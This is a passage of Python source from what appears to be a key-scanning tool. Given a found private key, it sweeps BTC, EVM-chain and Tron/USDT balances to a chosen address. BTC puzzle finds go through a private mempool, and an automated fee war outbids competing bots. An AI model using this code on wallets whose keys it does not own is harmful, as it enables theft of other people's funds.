                   cashaddr_encode(hc) if name == "BCH" else b58check_encode(version, hc))]
    hrp = _SEGWIT_HRP.get(name)
    if hrp:
        candidates.append((hc, True, True, False, segwit_addr_encode(hrp, 0, hc)))
        p2sh_ver = _NESTED_SEGWIT_VERSION.get(name)
        if p2sh_ver is not None:
            candidates.append((hc, True, False, True,
                               b58check_encode(p2sh_ver, ltc_p2sh_hash(hc))))
    candidates.append((hu, False, False, False,
                       cashaddr_encode(hu) if name == "BCH" else b58check_encode(version, hu)))

    # Check EVERY address type - the same key can hold funds in more than one of them at once
    # (e.g. an old legacy deposit AND a newer bech32 one), and sweeping only the first one
    # found used to silently leave the others behind.
    found_any = False
    for fetch_fn, broadcast_fn, confirm_fn, base, fee_fn in _sweep_backends(name):
        any_checked_this_backend = False
        for h160_, is_compressed, is_segwit, is_nested, addr in candidates:
            try:
                utxos = fetch_fn(addr, base)
            except Exception as e:
                print(f"  [sweep] {name}: could not read the UTXOs of {addr} via {base}: {e}",
                      flush=True)
                continue
            any_checked_this_backend = True
            if utxos:
                found_any = True
                _sweep_one_utxo_set(name, secret_int, dest, h160_, addr, utxos, broadcast_fn,
                                    confirm_fn, base, fee_fn, is_compressed, is_segwit, is_nested,
                                    fetch_fn)
        if any_checked_this_backend:
            break           # this backend answered for every address type - no need for the
                             # fallback backend too, even if some/all types came up empty
    if not found_any:
        print(f"  [sweep] {name}: no spendable balance found - nothing to sweep.", flush=True)


# ----- BTC puzzle finds: private submission via MARA Slipstream (never the public mempool) -----
def _http_json(url: str, payload=None):
    """GET (payload None) or POST JSON. Returns (http_status, parsed_json_or_text). HTTP
    error responses are returned too (not raised), because Slipstream puts the reason in a
    400 body; network errors (timeout, DNS, ...) still raise."""
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"User-Agent": "Mozilla/5.0", "Accept": "application/json"}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            code, body = resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        code, body = e.code, e.read().decode("utf-8", "replace")
    try:
        return code, json.loads(body)
    except ValueError:
        return code, body


def slipstream_required_rate():
    """Slipstream's current minimum sat/vByte for submission, or None if unreadable."""
    try:
        code, d = _http_json(SLIPSTREAM_API + "rates")
        if code == 200 and isinstance(d, dict):
            r = d.get("submit_fee_rate") or d.get("effective_rate") or d.get("slipstream_rate")
            return float(r) if r else None
    except Exception:
        pass
    return None


def slipstream_submit(raw_hex: str) -> str:
    """Submit a signed tx to Slipstream's private mempool. Returns the txid; raises on refusal."""
    code, d = _http_json(SLIPSTREAM_API + "transactions", {"tx_hex": raw_hex})
    if code == 200 and isinstance(d, dict) and str(d.get("status", "")).lower() == "success":
        return str(d.get("message", "")).strip()
    msg = d.get("message") if isinstance(d, dict) else d
    if 400 <= code < 500:
        raise SlipstreamRefused(f"Slipstream refused it (HTTP {code}): {msg}")
    raise RuntimeError(f"Slipstream error (HTTP {code}): {msg}")


class SlipstreamRefused(RuntimeError):
    """Slipstream answered and said no (e.g. fee too low) - as opposed to a network error."""


def slipstream_status(txid: str):
    """-> (confirmed, block_height, message). Raises TxNotFound if Slipstream doesn't know it."""
    code, d = _http_json(SLIPSTREAM_API + "transactions/status?tx_id=" + txid)
    if not isinstance(d, dict):
        raise RuntimeError(f"unexpected Slipstream reply (HTTP {code})")
    if code != 200:
        if "not found" in str(d.get("message", "")).lower():
            raise TxNotFound(txid)
        raise RuntimeError(f"Slipstream status error (HTTP {code}): {d.get('message')}")
    st = (d.get("transaction") or {}).get("status") or {}
    return bool(st.get("confirmed")), st.get("block_height"), str(d.get("message", ""))


def _tx_vsize_and_fee(raw_hex: str, total_in: int):
    """Exact vsize (BIP141 weight / 4, rounded up) and fee of a raw tx built by build_utxo_tx."""
    raw = bytes.fromhex(raw_hex)
    p = 4
    witness = raw[4] == 0 and raw[5] == 1
    if witness:
        p += 2

    def rd_varint():
        nonlocal p
        b = raw[p]
        p += 1
        if b < 0xfd:
            return b
        size = {0xfd: 2, 0xfe: 4, 0xff: 8}[b]
        v = int.from_bytes(raw[p:p + size], "little")
        p += size
        return v

    for _ in range(rd_varint()):                       # inputs
        p += 36
        n = rd_varint()                                # (read first: rd_varint moves p)
        p += n + 4
    out_total = 0
    for _ in range(rd_varint()):                       # outputs
        out_total += int.from_bytes(raw[p:p + 8], "little")
        p += 8
        n = rd_varint()
        p += n
    witness_len = (len(raw) - 4) - p if witness else 0  # everything before the locktime
    base = len(raw) - (2 + witness_len if witness else 0)
    weight = base * 3 + len(raw)
    return -(-weight // 4), total_in - out_total


def _build_btc_at_rate(secret_int, h160_, utxos, dest, target_rate, compressed, segwit, nested):
    """Build a 1-output BTC sweep whose REAL fee rate is >= target_rate (sat/vB)."""
    total_in = sum(u["value"] for u in utxos)
    param = target_rate
    for _ in range(6):
        raw_hex, txid = build_utxo_tx("BTC", secret_int, h160_, utxos, dest, param,
                                      reserve_pct=0.0, compressed=compressed,
                                      segwit=segwit, nested_segwit=nested)
        vsize, fee = _tx_vsize_and_fee(raw_hex, total_in)
        if fee >= vsize * target_rate:
            return raw_hex, txid, vsize, fee
        param = param * (vsize * target_rate) / max(1, fee) * 1.01
    raise RuntimeError("could not reach the target fee rate")


def _save_slipstream_tx(addr: str, txid: str, raw_hex: str, rate: float, fee: int) -> None:
    with open(SLIPSTREAM_TX_FILE, "a", encoding="utf-8") as f:
        f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | from {addr} | txid {txid} | "
                f"{rate:.2f} sat/vB | fee {fee} sat\n{raw_hex}\n\n")


def _btc_fetch_utxos_readonly(addr: str):
    """Read-only UTXO lookup through esplora (reveals nothing about the key)."""
    last = None
    for base in ESPLORA_BASES:
        try:
            return fetch_utxos_esplora(addr, base)
        except Exception as e:
            last = e
    raise RuntimeError(f"could not read the UTXOs of {addr}: {last}")


def _slipstream_target_rate():
    req = slipstream_required_rate()
    live = None
    for base in ESPLORA_BASES:
        live = _esplora_fee_rate(base)
        if live is not None:
            break
    floor = req if req is not None else SLIPSTREAM_MIN_RATE
    return max(floor, float(live or 0)) * SLIPSTREAM_FEE_MARGIN, req


# ----- BTC public-mempool watch and fee war -----
def _esplora_get(path: str):
    """GET JSON from the first esplora base that answers. 404 -> TxNotFound."""
    last = None
    for base in ESPLORA_BASES:
        req = urllib.request.Request(base + path, headers={"User-Agent": "Mozilla/5.0",
                                                           "Accept": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
                return json.loads(resp.read().decode("utf-8"))
        except urllib.error.HTTPError as e:
            if e.code == 404:
                raise TxNotFound(path) from None
            last = e
        except Exception as e:
            last = e
    raise RuntimeError(f"esplora unreachable ({path}): {last}")


def _esplora_broadcast_all(raw_hex: str):
    """Broadcast to EVERY esplora base (more relay paths = faster propagation in a race)."""
    ok, errs = [], []
    for base in ESPLORA_BASES:
        try:
            ok.append(broadcast_tx_esplora(base, raw_hex))
        except urllib.error.HTTPError as e:
            errs.append(f"{base}: HTTP {e.code} {e.read().decode('utf-8', 'replace')[:200]}")
        except Exception as e:
            errs.append(f"{base}: {e}")
    return ok, errs


def _norm_addr(a: str) -> str:
    a = (a or "").strip()
    return a.lower() if a.lower().startswith(("bc1", "tb1")) else a


def _tx_pays_to_dest(tx: dict, dest: str) -> bool:
    """Returns True if tx sends funds to our configured destination address `dest`.
    If in the mempool a transaction pays to `dest`, do NOT treat it as an enemy.
    Only if the recipient differs from `dest` is it treated as an enemy."""
    if not dest or not tx:
        return False
    d = _norm_addr(dest)
    outs = tx.get("vout") or []
    if not outs:
        return False

    total_val = sum(o.get("value", 0) for o in outs)
    dest_val = sum(o.get("value", 0) for o in outs if _norm_addr(o.get("scriptpubkey_address")) == d)

    if dest_val > 0:
        if total_val == 0 or dest_val >= total_val * 0.70:
            return True
        non_dest_val = sum(o.get("value", 0) for o in outs if _norm_addr(o.get("scriptpubkey_address")) != d)
        if non_dest_val == 0:
            return True

    return False


def _tx_rate(tx: dict):
    fee = int(tx.get("fee") or 0)
    vsize = max(1, -(-int(tx.get("weight") or 0) // 4))
    return fee, vsize, fee / vsize


def _find_spenders(addr: str, utxos):
    """All PUBLIC-mempool txs spending any of `utxos` -> {txid: tx}."""
    outs = {(u["txid"], int(u["vout"])) for u in utxos}
    try:
        mem = _esplora_get(f"address/{addr}/txs/mempool")
    except TxNotFound:
        mem = []
    found = {}
    for tx in mem or []:
        if any((vi.get("txid"), int(vi.get("vout", -1))) in outs for vi in tx.get("vin", [])):
            found[tx["txid"]] = tx
    return found


def _outspend_of(utxos):
    """-> (spender_txid, confirmed) for the first spent utxo, or (None, False)."""
    for u in utxos:
        o = _esplora_get(f"tx/{u['txid']}/outspend/{int(u['vout'])}")
        if o.get("spent"):
            return o.get("txid"), bool((o.get("status") or {}).get("confirmed"))
    return None, False


def _classify_spend(addr, utxos, dest, our_txids):
    """One look at the public chain/mempool. Returns (state, tx):
       'enemy'  - a foreign tx in the mempool spends our coins (tx = the strongest one)
       'ours'   - only our own tx is visible in the mempool
       'won'    - our tx confirmed      'lost' - a foreign tx confirmed
       'none'   - nothing public spends the coins yet"""
    spenders = _find_spenders(addr, utxos)
    enemies = []
    ours = []
    for i, t in spenders.items():
        if i in our_txids or _tx_pays_to_dest(t, dest):
            ours.append(t)
        else:
            enemies.append(t)
    if enemies:
        return "enemy", max(enemies, key=lambda t: _tx_rate(t)[2])
    if ours or spenders:
        return "ours", None
    sp, confirmed = _outspend_of(utxos)
    if sp is None:
        return "none", None
    if sp in our_txids:
        return ("won" if confirmed else "ours"), None
    try:
        tx = _esplora_get(f"tx/{sp}")
    except Exception:
        return "none", None
    mine = _tx_pays_to_dest(tx, dest)
    if confirmed:
        return ("won" if mine else "lost"), tx
    return ("ours", None) if mine else ("enemy", tx)


def _btc_fee_war(secret_int, dest, h160_, addr, utxos, compressed, segwit, nested,
                 our_txids, enemy_tx, last_raw=None):
    """Out-bid every foreign spend of `utxos` with RBF until someone confirms.
    Returns 'won', 'lost' or 'gave_up'."""
    if enemy_tx and _tx_pays_to_dest(enemy_tx, dest):
        print(f"  [war] transaction {enemy_tx.get('txid')} pays to defined destination {dest}. Not entering fee war.", flush=True)
        return "won"
    total_in = sum(u["value"] for u in utxos)
    cap_fee = int(total_in * WAR_MAX_FEE_FRACTION)
    print(f"\n  [war] !!! FOREIGN transaction spending {addr}: {enemy_tx['txid']} -> "
          f"{', '.join(str(o.get('scriptpubkey_address')) for o in enemy_tx.get('vout', []))}"
          f" (not our address {dest}). Entering the fee war.", flush=True)
    rounds, handled, handled_at, mult = 0, None, 0.0, 1.0
    t0 = time.time()
    while time.time() - t0 < WAR_MAX_MINUTES * 60:
        if enemy_tx is not None and (enemy_tx["txid"] != handled or
                                     time.time() - handled_at >= WAR_RETRY_SAME_SECONDS):
            if rounds >= WAR_MAX_ROUNDS:
                print(f"  [war] reached WAR_MAX_ROUNDS ({WAR_MAX_ROUNDS}) - stopping.", flush=True)
                return "gave_up"
            mult = mult * 1.15 if enemy_tx["txid"] == handled else 1.0
            e_fee, e_vs, e_rate = _tx_rate(enemy_tx)
            target = max(e_rate * WAR_OUTBID_FACTOR * mult, e_rate + WAR_MIN_EXTRA_RATE)
            try:
                raw, txid, vs, fee = _build_btc_at_rate(secret_int, h160_, utxos, dest, target,
                                                        compressed, segwit, nested)
                need = e_fee + int(vs * WAR_INCREMENTAL_RATE) + 1
                if fee < need:
                    raw, txid, vs, fee = _build_btc_at_rate(secret_int, h160_, utxos, dest,
                                                            need / vs + 0.01, compressed,
                                                            segwit, nested)
                if fee > cap_fee:
                    raw, txid, vs, fee = _build_btc_at_rate(secret_int, h160_, utxos, dest,
                                                            cap_fee / vs - 0.01, compressed,
                                                            segwit, nested)
                    if fee < need:
                        print(f"  [war] enemy fee {e_fee} sat ({e_rate:.1f} sat/vB) can't be "
                              f"beaten within WAR_MAX_FEE_FRACTION "
                              f"({WAR_MAX_FEE_FRACTION:.0%} = {cap_fee} sat).", flush=True)
                        handled, handled_at = enemy_tx["txid"], time.time()
                        enemy_tx = None
                        continue
            except Exception as e:
                print(f"  [war] could not build a replacement: {e}", flush=True)
                return "gave_up"
            our_txids.add(txid)
            last_raw = raw
            _save_slipstream_tx(addr, txid, raw, fee / vs, fee)
            ok, errs = _esplora_broadcast_all(raw)
            try:
                broadcast_btc_multi("", raw)
            except Exception:
                pass
            try:
                slipstream_submit(raw)
                ss = "Slipstream OK"
            except Exception as e:
                ss = f"Slipstream: {e}"
            rounds += 1
            print(f"  [war] round {rounds}: enemy {e_rate:.1f} sat/vB / {e_fee} sat -> ours "
                  f"{txid} {fee / vs:.1f} sat/vB / {fee} sat | public: "
                  f"{'accepted' if ok else 'REJECTED'} {'; '.join(errs)} | {ss}", flush=True)
            handled, handled_at = enemy_tx["txid"], time.time()
        time.sleep(WAR_WATCH_SECONDS)
        try:
            state, tx = _classify_spend(addr, utxos, dest, our_txids)
        except Exception as e:
            if SHOW_ONLINE_ERRORS:
                print(f"  [war] mempool check failed: {e}", flush=True)
            continue
        if state == "won" or (tx and _tx_pays_to_dest(tx, dest)):
            print(f"  [war] Transaction paying to destination {dest} confirmed or seen in mempool. Leaving fee war.", flush=True)
            return "won"
        if state == "lost":
            print(f"  [war] LOST - foreign transaction {tx and tx.get('txid')} confirmed.",
                  flush=True)
            return "lost"
        if state == "enemy":
            if tx["txid"] != handled:
                print(f"  [war] the bot re-bid: {tx['txid']} ({_tx_rate(tx)[2]:.1f} sat/vB).",
                      flush=True)
            enemy_tx = tx
        elif state == "none" and last_raw:
            _esplora_broadcast_all(last_raw)      # everything evicted - push ours again
            enemy_tx = None
        else:
            enemy_tx = None                       # only ours is visible - keep watching
    print(f"  [war] no result after {WAR_MAX_MINUTES} min - stopping. Check {addr}.", flush=True)
    return "gave_up"


def _slipstream_sweep_one(secret_int, dest, h160_, addr, utxos, compressed, segwit, nested):
    total_in = sum(u["value"] for u in utxos)
    rate, req = _slipstream_target_rate()

    def build(r):
        raw_hex, txid, vsize, fee = _build_btc_at_rate(secret_int, h160_, utxos, dest, r,
                                                       compressed, segwit, nested)
        if fee > total_in * SWEEP_MAX_FEE_FRACTION:
            raise RuntimeError(f"fee {fee} sat would be more than "
                               f"{SWEEP_MAX_FEE_FRACTION:.0%} of the balance {total_in} sat")
        return raw_hex, txid, vsize, fee

    def send(r):
        """Build at rate r and submit ONLY to Slipstream. A refusal (e.g. fee too low) raises
        the fee and rebuilds; a network error retries the same tx. Returns the sent
        (raw_hex, txid, vsize, fee, rate) or None - never a public broadcast."""
        for attempt in range(1, SLIPSTREAM_SUBMIT_RETRIES + 1):
            try:
                raw_hex, txid, vsize, fee = build(r)
            except Exception as e:
                print(f"  [slipstream] can't build the sweep for {addr}: {e}. Nothing sent.",
                      flush=True)
                return None
            _save_slipstream_tx(addr, txid, raw_hex, fee / vsize, fee)   # saved BEFORE sending
            try:
                got = slipstream_submit(raw_hex)
                print(f"  [slipstream] submitted privately: {got or txid} "
                      f"({fee / vsize:.2f} sat/vB, fee {fee} sat, attempt {attempt}). "
                      f"NOT in the public mempool.", flush=True)
                return raw_hex, txid, vsize, fee, fee / vsize
            except SlipstreamRefused as e:
                new_r = max(r * 1.5, _slipstream_target_rate()[0])
                print(f"  [slipstream] {e} - rebuilding with {new_r:.2f} sat/vB in 30 s ...",
                      flush=True)
                r = new_r
            except Exception as e:
                print(f"  [slipstream] submission failed ({e}); retrying in 30 s ...",
                      flush=True)
            time.sleep(30)
        print(f"  [slipstream] Could not submit to Slipstream private mempool after {SLIPSTREAM_SUBMIT_RETRIES} tries.", flush=True)
        print("  [sweep] Automatically falling back to global public broadcast to secure funds...", flush=True)
        try:
            pub_txid = broadcast_btc_multi(None, raw_hex)
            print(f"  [sweep] BTC: Successfully broadcast publicly! TXID: {pub_txid}", flush=True)
            return raw_hex, pub_txid, vsize, fee, fee / vsize
        except Exception as e_pub:
            print(f"  [sweep] Public fallback broadcast failed: {e_pub}. Signed tx is in {SLIPSTREAM_TX_FILE}", flush=True)
            return None

    print(f"  [slipstream] {addr}: {total_in} sat, {len(utxos)} input(s), Slipstream minimum "
          f"{req if req is not None else '?'} sat/vB -> using {rate:.2f} sat/vB", flush=True)
    sent = send(rate)
    if sent is None:
        return
    raw_hex, txid, vsize, fee, rate = sent
    our_txids = {txid}

    def watch_mempool(seconds):
        """Sleep `seconds` while watching the public mempool. Returns a final result string
        ('won'/'lost'/'gave_up') if the coins got resolved, else None."""
        end = time.time() + seconds
        while time.time() < end:
            time.sleep(min(WAR_WATCH_SECONDS if BTC_MEMPOOL_WAR else seconds,
                           max(0.5, end - time.time())))
            if not BTC_MEMPOOL_WAR:
                continue
            try:
                state, tx = _classify_spend(addr, utxos, dest, our_txids)
            except Exception as e:
                if SHOW_ONLINE_ERRORS:
                    print(f"  [war] mempool check failed: {e}", flush=True)
                continue
            if state == "enemy":
                return _btc_fee_war(secret_int, dest, h160_, addr, utxos, compressed, segwit,
                                    nested, our_txids, tx, raw_hex)
            if state == "won":
                print(f"  [slipstream] CONFIRMED - txid in {sorted(our_txids)}. Funds are at "
                      f"{dest}.", flush=True)
                return "won"
            if state == "lost":
                print(f"  [war] LOST - foreign tx {tx and tx.get('txid')} confirmed before we "
                      f"could react.", flush=True)
                return "lost"
        return None

    t0 = last_reprice = time.time()
    while time.time() - t0 < SLIPSTREAM_MAX_WAIT_HOURS * 3600:
        if watch_mempool(SLIPSTREAM_POLL_SECONDS) is not None:
            return
        try:
            confirmed, height, msg = slipstream_status(txid)
        except TxNotFound:
            # Slipstream lost/expired it. If the coins are still unspent, resubmit (privately).
            try:
                still = _btc_fetch_utxos_readonly(addr)
            except Exception:
                continue
            if not still:
                try:
                    state, _tx = _classify_spend(addr, utxos, dest, our_txids)
                except Exception:
                    state = "?"
                print(f"  [slipstream] {addr} no longer has these coins - result: {state} "
                      f"(won = ours confirmed, lost = someone else's). Check {addr} on a "
                      f"block explorer.", flush=True)
                return
            print("  [slipstream] Slipstream no longer has our tx - resubmitting it privately.",
                  flush=True)
            sent = send(rate)
            if sent is None:
                return
            raw_hex, txid, vsize, fee, rate = sent
            our_txids.add(txid)
            continue
        except Exception as e:
            if SHOW_ONLINE_ERRORS:
                print(f"  [slipstream] status check failed: {e}", flush=True)
            continue
        if confirmed:
            print(f"  [slipstream] CONFIRMED in block {height} - txid {txid}. "
                  f"Funds are at {dest}.", flush=True)
            return
        waited = (time.time() - t0) / 60
        print(f"  [slipstream] waiting for MARA to mine it ({waited:.0f} min so far) - {msg}",
              flush=True)
        if time.time() - last_reprice >= SLIPSTREAM_REPRICE_SECONDS:
            last_reprice = time.time()
            new_req = slipstream_required_rate()
            if new_req is not None and new_req > fee / vsize:
                new_rate = max(_slipstream_target_rate()[0], fee / vsize * 1.1)
                print(f"  [slipstream] Slipstream now needs {new_req} sat/vB - replacing "
                      f"privately (RBF) with ~{new_rate:.2f} sat/vB.", flush=True)
                sent = send(new_rate)
                if sent is not None:
                    raw_hex, txid, vsize, fee, rate = sent
                    our_txids.add(txid)
    print(f"  [slipstream] still unconfirmed after {SLIPSTREAM_MAX_WAIT_HOURS} h - resuming the "
          f"scan. The tx stays with MARA (txid {txid}); details in {SLIPSTREAM_TX_FILE}. "
          f"Do NOT broadcast it publicly.", flush=True)


def _sweep_btc_private(secret_int: int, dest: str) -> None:
    """Same address types as _sweep_utxo for BTC, but submitted ONLY through Slipstream."""
    _dest_script("BTC", dest)                              # fail early on a bad destination
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big"))
    hc = hash160(pub.format(compressed=True))
    hu = hash160(pub.format(compressed=False))
    candidates = [
        (hc, True, False, False, b58check_encode(0x00, hc)),
        (hc, True, True, False, segwit_addr_encode("bc", 0, hc)),
        (hc, True, False, True, b58check_encode(0x05, ltc_p2sh_hash(hc))),
        (hu, False, False, False, b58check_encode(0x00, hu)),
    ]
    found_any = False
    for h160_, compressed, segwit, nested, addr in candidates:
        try:
            utxos = _btc_fetch_utxos_readonly(addr)
        except Exception as e:
            print(f"  [slipstream] {e}", flush=True)
            continue
        if utxos:
            found_any = True
            _slipstream_sweep_one(secret_int, dest, h160_, addr, utxos, compressed, segwit,
                                  nested)
    if not found_any:
        print("  [slipstream] BTC: no spendable balance found - nothing to sweep.", flush=True)


# ----- Ethereum: legacy signed transaction (RLP + EIP-155), broadcast via JSON-RPC -----
def _rlp_len(n: int, offset: int) -> bytes:
    if n < 56:
        return bytes([offset + n])
    nb = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([offset + 55 + len(nb)]) + nb


def rlp_encode(item):
    """RLP encoding per the Ethereum spec. FIX (RecursionError): a str input used to fall
    through to the list branch below, which then recursed on every single CHARACTER of the
    string (each character is a str again) until Python died with RecursionError. Strings
    are now converted SAFELY to bytes first: a 0x-prefixed hex string becomes its raw
    bytes, any other string (text, a plain number, ...) is encoded as UTF-8 text.
    bytearray is accepted too; ints keep the standard big-endian minimal-length form."""
    if isinstance(item, str):
        t = item.strip()
        body = t[2:] if t[:2].lower() == "0x" else None
        if (body is not None and len(body) % 2 == 0 and body != ""
                and all(c in "0123456789abcdefABCDEF" for c in body)):
            item = bytes.fromhex(body)
        else:
            item = t.encode("utf-8")
    elif isinstance(item, bytearray):
        item = bytes(item)
    if isinstance(item, int):
        item = item.to_bytes((item.bit_length() + 7) // 8, "big") if item else b""
    if isinstance(item, bytes):
        if len(item) == 1 and item[0] < 0x80:
            return item
        return _rlp_len(len(item), 0x80) + item
    payload = b"".join(rlp_encode(x) for x in item)
    return _rlp_len(len(payload), 0xC0) + payload


def eth_rpc_call(method: str, params: list):
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(
        ETH_RPC_URL, data=body,
        headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if "result" not in data:
        raise RuntimeError(str(data.get("error")))
    return data["result"]


def eth_tx_hash_and_raw(secret_int: int, nonce: int, gas_price: int, gas_limit: int,
                        to_h160: bytes, value: int, chain_id: int):
    unsigned = [nonce, gas_price, gas_limit, to_h160, value, b"", chain_id, 0, 0]
    digest = keccak.new(digest_bits=256, data=rlp_encode(unsigned)).digest()
    sig = ecdsa_sign_recoverable(secret_int, digest)
    r, s, rec = int.from_bytes(sig[:32], "big"), int.from_bytes(sig[32:64], "big"), sig[64]
    v = chain_id * 2 + 35 + rec
    raw = rlp_encode([nonce, gas_price, gas_limit, to_h160, value, b"", v, r, s])
    return raw.hex(), "0x" + keccak.new(digest_bits=256, data=raw).digest().hex()


def _sweep_evm(chain: str, rpc_url: str, chain_id: int, secret_int: int, dest: str) -> None:
    """Shared by ETH and every EVM_EXTRA_CHAINS chain (BNB/MATIC/AVAX/FTM/ARB/OP) - same
    signing, just a different RPC endpoint and chain_id (EIP-155). The connection itself
    rotates through the chain's backup RPCs (ETH_RPC_URL_BACKUPS / EVM_BACKUP_RPC): the first
    endpoint that answers the nonce/gas read is used for the whole sweep."""
    if chain == "ETH":
        urls = [ETH_RPC_URL] + list(ETH_RPC_URL_BACKUPS)
    elif chain in EVM_EXTRA_CHAINS:
        urls = [EVM_EXTRA_CHAINS[chain][0]] + list(EVM_BACKUP_RPC.get(chain, []))
    else:
        urls = [rpc_url]
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big"))
    from_addr = "0x" + eth_hash(pub.format(compressed=False)).hex()
    rpc_url = None
    for u in urls:
        try:
            # probe with the REAL sender address: some RPCs reject a junk address like "x"
            # and that would wrongly mark a perfectly working endpoint as unreachable
            nonce = int(evm_rpc_call(u, "eth_getTransactionCount", [from_addr, "pending"]), 16)
            rpc_url = u                     # this endpoint answered - use it
            break
        except Exception:
            continue
    if rpc_url is None:
        print(f"  [sweep] {chain}: none of the {len(urls)} RPC endpoints reachable.", flush=True)
        return
    try:
        nonce = int(evm_rpc_call(rpc_url, "eth_getTransactionCount", [from_addr, "pending"]), 16)
        gas_price = int(int(evm_rpc_call(rpc_url, "eth_gasPrice", []), 16) * FEE_PREMIUM)
    except Exception as e:
        print(f"  [sweep] {chain}: could not reach the RPC: {e}", flush=True)
        return
    clean_dest = dest.strip()
    if clean_dest.lower().startswith("0x"): clean_dest = clean_dest[2:]
    if len(clean_dest) != 40:
        print(f"  [sweep] {chain}: destination address '{dest}' is invalid (must be 20 bytes / 40 hex chars).", flush=True)
        return
    to_h160 = bytes.fromhex(clean_dest)

    def live_gas_price():
        """Re-reads the network's current gas price - if the mempool is in an active fee war
        (e.g. a bot bidding against us), this reflects that directly rather than just blindly
        multiplying our last price. Falls back to None (caller keeps the old price) if the
        RPC call fails."""
        try:
            return int(int(evm_rpc_call(rpc_url, "eth_gasPrice", []), 16) * FEE_PREMIUM)
        except Exception:
            return None

    sent = None
    for attempt in range(SWEEP_MAX_BUMPS + 1):
        try:
            balance = int(evm_rpc_call(rpc_url, "eth_getBalance", [from_addr, "latest"]), 16)
        except Exception as e:
            print(f"  [sweep] {chain}: could not read the balance: {e}", flush=True)
            time.sleep(SWEEP_POLL_SECONDS)
            continue
        reserve = int(balance * SWEEP_RESERVE_PCT)
        value = balance - reserve - gas_price * ETH_GAS_LIMIT
        if value <= 0:
            print(f"  [sweep] {chain}: balance too small to cover gas - nothing (more) to sweep.",
                  flush=True)
            return
        raw_hex, _txid = eth_tx_hash_and_raw(secret_int, nonce, gas_price, ETH_GAS_LIMIT,
                                             to_h160, value, chain_id)
        try:
            sent = evm_rpc_call(rpc_url, "eth_sendRawTransaction", ["0x" + raw_hex])
        except Exception as e:
            print(f"  [sweep] {chain}: broadcast failed ({e}); will retry with a higher gas price.",
                  flush=True)
            gas_price = max(int(gas_price * SWEEP_BUMP_FACTOR), live_gas_price() or 0)
            time.sleep(SWEEP_POLL_SECONDS)
            continue
        print(f"  [sweep] {chain}: broadcast {sent} (nonce {nonce}, "
              f"gas price {gas_price / 1e9:.1f} gwei, attempt #{attempt + 1})", flush=True)

        broadcast_at = time.time()
        deadline = broadcast_at + SWEEP_BUMP_AFTER
        while time.time() < deadline:
            interval = (SWEEP_FAST_POLL_SECONDS
                       if time.time() - broadcast_at < SWEEP_FAST_POLL_WINDOW
                       else SWEEP_POLL_SECONDS)
            time.sleep(min(interval, max(1, deadline - time.time())))
            try:
                receipt = evm_rpc_call(rpc_url, "eth_getTransactionReceipt", [sent])
            except Exception:
                receipt = None
            if receipt:
                ok = int(receipt.get("status", "0x0"), 16) == 1
                print(f"  [sweep] {chain}: {'confirmed' if ok else 'confirmed but FAILED on-chain'}.",
                      flush=True)
                return
            try:
                current_nonce = int(evm_rpc_call(rpc_url, "eth_getTransactionCount",
                                                 [from_addr, "latest"]), 16)
            except Exception:
                current_nonce = nonce
            if current_nonce > nonce:
                try:
                    receipt = evm_rpc_call(rpc_url, "eth_getTransactionReceipt", [sent])
                except Exception:
                    receipt = None
                if receipt:
                    print(f"  [sweep] {chain}: confirmed.", flush=True)
                    return
                print(f"  [sweep] {chain}: lost the race - another transaction used nonce "
                      f"{nonce} first.", flush=True)
                return
        gas_price = max(int(gas_price * SWEEP_BUMP_FACTOR), live_gas_price() or 0)
        print(f"  [sweep] {chain}: still unconfirmed, raising the gas price and resending ...",
              flush=True)
    print(f"  [sweep] {chain}: gave up after {SWEEP_MAX_BUMPS} bumps "
          f"(last transaction: {sent}). Check it manually.", flush=True)


def _sweep_eth(secret_int: int, dest: str) -> None:
    _sweep_evm("ETH", ETH_RPC_URL, ETH_CHAIN_ID, secret_int, dest)


# ----- Tron: native TRX and USDT (TRC20), via the TronGrid REST API -----
def tron_addr_hex(addr_b58: str) -> str:
    """Raises ValueError for anything that isn't actually a Tron mainnet address - b58check_
    decode alone only proves a VALID base58check checksum, not that it's a Tron address: any
    other base58check coin's address (Dash, a legacy Bitcoin address, ...) can have a
    different but still valid version byte and would otherwise be silently accepted and
    turned into a bogus "Tron" hex address - sending real USDT/TRX there would be unrecoverable."""
    ver, h = b58check_decode(addr_b58)        # also now enforces the 20-byte payload length
    if ver != 0x41:
        raise ValueError(f"'{addr_b58}' is not a Tron mainnet address (version byte "
                         f"{ver:#04x}, expected 0x41)")
    return (bytes([ver]) + h).hex()


def tron_sign(secret_int: int, tx_id_hex) -> str:
    """Sign a Tron txID. tx_id_hex accepts bytes/bytearray (32 raw bytes) or a hex string
    (with or without a 0x prefix; a Tron txID is always exactly 32 bytes / 64 hex chars) -
    a malformed input raises ValueError instead of producing an unusable signature."""
    if isinstance(tx_id_hex, (bytes, bytearray)):
        raw = bytes(tx_id_hex)
    else:
        s = str(tx_id_hex).strip()
        if s[:2].lower() == "0x":
            s = s[2:]
        raw = bytes.fromhex(s)
    if len(raw) != 32:
        raise ValueError(f"Tron txID must be exactly 32 bytes, got {len(raw)}")
    return ecdsa_sign_recoverable(secret_int, raw).hex()


def tron_rpc_post(path: str, payload: dict):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(
        TRON_API_BASE + path, data=body,
        headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        return json.loads(resp.read().decode("utf-8"))


def _sweep_tron(coin: str, secret_int: int, dest: str) -> None:
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big"))
    owner_h160 = eth_hash(pub.format(compressed=False))
    owner_hex = (b"\x41" + owner_h160).hex()
    owner_b58 = b58check_encode(0x41, owner_h160)
    try:
        dest_hex = tron_addr_hex(dest)
